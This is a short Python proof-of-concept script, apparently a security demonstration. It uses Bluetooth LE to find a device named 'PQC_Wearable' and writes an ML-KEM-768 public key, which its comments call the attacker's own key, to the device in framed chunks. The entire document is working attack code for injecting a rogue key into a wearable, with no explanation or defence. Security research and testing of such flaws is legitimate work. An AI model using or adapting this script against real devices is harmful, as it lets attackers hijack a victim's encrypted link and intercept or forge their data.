import asyncio
from bleak import BleakClient, BleakScanner
from kyber_py.ml_kem import ML_KEM_768

RX = "1234567a-1234-5678-1234-56789abcdef0"

async def main():
    pk, _ = ML_KEM_768.keygen()                 # an attacker's own key
    dev = await BleakScanner.find_device_by_name("PQC_Wearable", timeout=15)
    async with BleakClient(dev) as c:
        payload = max(min(c.mtu_size - 3, 244) - 3, 17)
        total = (len(pk) + payload - 1) // payload
        for i in range(total):
            frame = bytes([0x7F, i, total]) + pk[i*payload:(i+1)*payload]
            await c.write_gatt_char(RX, frame, response=True)
        print(f"Wrote attacker key ({len(pk)} B) to the watch")

asyncio.run(main())